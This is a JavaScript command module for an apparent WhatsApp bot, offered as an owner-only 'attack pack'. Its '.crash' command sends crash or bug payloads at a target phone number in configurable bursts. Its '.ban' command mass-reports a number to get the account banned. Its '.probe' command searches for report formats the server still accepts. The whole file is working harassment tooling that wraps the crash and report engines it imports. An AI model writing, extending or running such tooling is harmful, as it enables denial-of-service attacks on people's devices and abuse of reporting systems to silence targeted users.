import config from '../../config.js';
import { jidToNumber } from '../lib/text.js';
import { crash, MODES } from '../lib/crash.js';
import {
  massReport,
  blockTarget,
  jidOf,
  REASONS,
  SHAPE_NAMES,
  getPinned,
} from '../lib/report.js';

/**
 * ATTACK PACK
 * ===========
 * Owner-only. Two engines live behind these commands:
 *
 *   • crash engine  (src/lib/crash.js)   — the bug/stanza driver
 *   • report engine (src/lib/report.js)  — the spam-IQ reporter
 *
 * Both are long-running, so this module keeps one shared run-state:
 * only one job at a time, and `.stopattack` flips a flag the event
 * callback checks on every tick — that's how you get out early without
 * killing the process.
 *
 * Nothing here is wired to a number: the target is whatever you pass, and
 * the sender is whatever session the bot is running on.
 */

const run = {
  active: false,
  halted: false,
  kind: null,
  startedAt: 0,
};

function busy() {
  if (!run.active) return false;
  const secs = Math.round((Date.now() - run.startedAt) / 1000);
  return `⚠️ A *${run.kind}* job is already running (${secs}s in).\nUse *${config.bot.prefix}stopattack* first.`;
}

/** Target resolution: replied-to / mentioned JID first, then a bare number. */
function targetOf(ctx) {
  const jid = ctx.targetJid();
  if (jid) return jidToNumber(jid);
  const raw = ctx.args.find((a) => /^\+?\d{7,}$/.test(a.replace(/[\s-]/g, '')));
  return raw ? raw.replace(/[^0-9]/g, '') : null;
}

function isNum(v) {
  return /^\+?\d{7,}$/.test(String(v || '').replace(/[\s-]/g, ''));
}

/** Progress ticker: one edit-free message every N events, no spam. */
function ticker(ctx, every, label) {
  let seen = 0;
  let sent = 0;
  return async (evt) => {
    if (run.halted) throw new Error('__halted__');
    seen++;
    if (seen % every !== 0) return;
    sent++;
    if (sent > 12) return; // hard cap: a 5000-count job must not flood the chat
    const ok = evt?.ok === true ? '✅' : evt?.ok === false ? '✕' : '·';
    await ctx.reply(`${label} ${seen} — last: ${ok} ${evt?.shape ?? evt?.mode ?? ''}`.trim()).catch(() => {});
  };
}

async function guard(ctx, kind) {
  const b = busy();
  if (b) {
    await ctx.reply(b);
    return false;
  }
  run.active = true;
  run.halted = false;
  run.kind = kind;
  run.startedAt = Date.now();
  return true;
}

function finish() {
  run.active = false;
  run.halted = false;
  run.kind = null;
}

export default [
  // ------------------------------------------------------------------
  // CRASHER
  // ------------------------------------------------------------------
  {
    name: 'crash',
    aliases: ['bug', 'xcrash'],
    category: 'attack',
    description: 'Fire crash/bug payloads at a number',
    usage: '.crash <number> [mode] [count] [threads]',
    ownerOnly: true,
    async execute(ctx) {
      const target = targetOf(ctx);
      if (!target) {
        return ctx.reply(
          `Usage: ${config.bot.prefix}crash <number> [mode] [count] [threads]\n` +
            `Modes: ${MODES.join(' · ')}`
        );
      }

      // args after the number (or from index 0 when the target came from a reply)
      const rest = ctx.args.filter((a) => a.replace(/[^0-9]/g, '') !== target);
      const mode = rest.find((a) => MODES.includes(String(a).toLowerCase())) || 'combo';
      const nums = rest.filter((a) => /^\d+$/.test(a)).map(Number);
      const count = Math.min(Math.max(nums[0] || 200, 1), 2000);
      const threads = Math.min(Math.max(nums[1] || 3, 1), 10);

      if (!(await guard(ctx, 'crash'))) return;

      await ctx.reply(
        `💥 *Crash job started*\n` +
          `› target: ${target}\n› mode: ${mode}\n› count: ${count} · threads: ${threads}\n\n` +
          `*${config.bot.prefix}stopattack* to abort.`
      );

      try {
        const stats = await crash({
          sessions: [ctx.sock],
          target,
          mode,
          count,
          threads,
          onEvent: ticker(ctx, Math.max(5, Math.round(count / 8)), '💥 sent'),
        });
        await ctx.reply(
          `✅ *Crash job done*\n` +
            `› sent: ${stats?.sent ?? stats?.count ?? '—'}\n` +
            `› failed: ${stats?.failed ?? 0}\n` +
            `› mode: ${mode}`
        );
      } catch (err) {
        await ctx.reply(
          err.message === '__halted__'
            ? '⏹ Stopped by you.'
            : `❌ Crash job died: ${err.message}`
        );
      } finally {
        finish();
      }
    },
  },

  // ------------------------------------------------------------------
  // REPORT / BAN ENGINE
  // ------------------------------------------------------------------
  {
    name: 'ban',
    aliases: ['report', 'massreport'],
    category: 'attack',
    description: 'Mass-report a number to trigger a ban',
    usage: '.ban <number> [rounds] [reason]',
    ownerOnly: true,
    async execute(ctx) {
      const target = targetOf(ctx);
      if (!target) {
        return ctx.reply(
          `Usage: ${config.bot.prefix}ban <number> [rounds] [reason]\n` +
            `Reasons: ${REASONS.join(' · ')}`
        );
      }

      const rest = ctx.args.filter((a) => a.replace(/[^0-9]/g, '') !== target);
      const rounds = Math.min(Math.max(Number(rest.find((a) => /^\d+$/.test(a))) || 60, 1), 1000);
      const reason =
        rest.find((a) => REASONS.includes(String(a).toLowerCase())) || 'spam';

      if (!(await guard(ctx, 'report'))) return;

      await ctx.reply(
        `🚩 *Report job started*\n` +
          `› target: ${target}\n› rounds: ${rounds}\n› reason: ${reason}\n` +
          `› pinned shape: ${getPinned() ?? 'auto (probing)'}\n\n` +
          `*${config.bot.prefix}stopattack* to abort.`
      );

      try {
        const stats = await massReport({
          sessions: [ctx.sock],
          target,
          rounds,
          reason,
          reasonMix: true,
          alsoBlock: true,
          attachMessage: true,
          onEvent: ticker(ctx, Math.max(3, Math.round(rounds / 8)), '🚩 report'),
        });
        await ctx.reply(
          `✅ *Report job done*\n` +
            `› accepted: ${stats?.accepted ?? 0}\n` +
            `› rejected: ${stats?.rejected ?? 0}\n` +
            `› pinned shape: ${getPinned() ?? 'none found'}`
        );
      } catch (err) {
        await ctx.reply(
          err.message === '__halted__'
            ? '⏹ Stopped by you.'
            : `❌ Report job died: ${err.message}`
        );
      } finally {
        finish();
      }
    },
  },

  // ------------------------------------------------------------------
  // PROBE / BLOCK / INFO / KILL
  // ------------------------------------------------------------------
  {
    name: 'probe',
    aliases: ['findshape'],
    category: 'attack',
    description: 'Find which report stanza shape still works',
    usage: '.probe <number>',
    ownerOnly: true,
    async execute(ctx) {
      const target = targetOf(ctx);
      if (!target) return ctx.reply(`Usage: ${config.bot.prefix}probe <number>`);
      if (!(await guard(ctx, 'probe'))) return;

      await ctx.reply(`🔍 Probing ${SHAPE_NAMES.length} report shapes against ${target}…`);
      try {
        const stats = await massReport({
          sessions: [ctx.sock],
          target,
          rounds: SHAPE_NAMES.length,
          probe: true,
          alsoBlock: false,
          reasonMix: true,
          onEvent: ticker(ctx, 1, '🔍 probe'),
        });
        await ctx.reply(
          `🔍 *Probe done*\n` +
            `› live shape: *${getPinned() ?? 'none'}*\n` +
            `› accepted: ${stats?.accepted ?? 0}\n\n` +
            (getPinned()
              ? 'Pinned — `.ban` will use it first from now on.'
              : 'Nothing stuck. The server dropped every shape; try again later.')
        );
      } catch (err) {
        await ctx.reply(err.message === '__halted__' ? '⏹ Stopped.' : `❌ Probe failed: ${err.message}`);
      } finally {
        finish();
      }
    },
  },

  {
    name: 'blocktarget',
    aliases: ['btarget'],
    category: 'attack',
    description: 'Block a number (adds a signal on top of a report)',
    usage: '.blocktarget <number>',
    ownerOnly: true,
    async execute(ctx) {
      const target = targetOf(ctx);
      if (!target) return ctx.reply(`Usage: ${config.bot.prefix}blocktarget <number>`);
      const ok = await blockTarget(ctx.sock, jidOf(target));
      await ctx.reply(ok ? `🚫 Blocked ${target}` : `❌ Could not block ${target}`);
    },
  },

  {
    name: 'modes',
    aliases: ['attackmodes'],
    category: 'attack',
    description: 'List crash modes and report shapes',
    usage: '.modes',
    ownerOnly: true,
    async execute(ctx) {
      await ctx.reply(
        `*CRASH MODES*\n${MODES.map((m) => `› ${m}`).join('\n')}\n\n` +
          `*REPORT SHAPES*\n${SHAPE_NAMES.map((s) => `› ${s}`).join('\n')}\n\n` +
          `*REASONS*\n${REASONS.join(' · ')}\n\n` +
          `pinned: ${getPinned() ?? 'none'}`
      );
    },
  },

  {
    name: 'stopattack',
    aliases: ['halt', 'stopjob'],
    category: 'attack',
    description: 'Abort a running crash/report job',
    usage: '.stopattack',
    ownerOnly: true,
    async execute(ctx) {
      if (!run.active) return ctx.reply('Nothing is running.');
      run.halted = true;
      await ctx.reply('⏹ Halt signal sent — the job stops on its next tick.');
    },
  },

  {
    name: 'attackstatus',
    aliases: ['jobstatus'],
    category: 'attack',
    description: 'Show the current attack job state',
    usage: '.attackstatus',
    ownerOnly: true,
    async execute(ctx) {
      if (!run.active) return ctx.reply('No job running.');
      const secs = Math.round((Date.now() - run.startedAt) / 1000);
      await ctx.reply(`⚙️ *${run.kind}* running for ${secs}s${run.halted ? ' (halting…)' : ''}`);
    },
  },
];
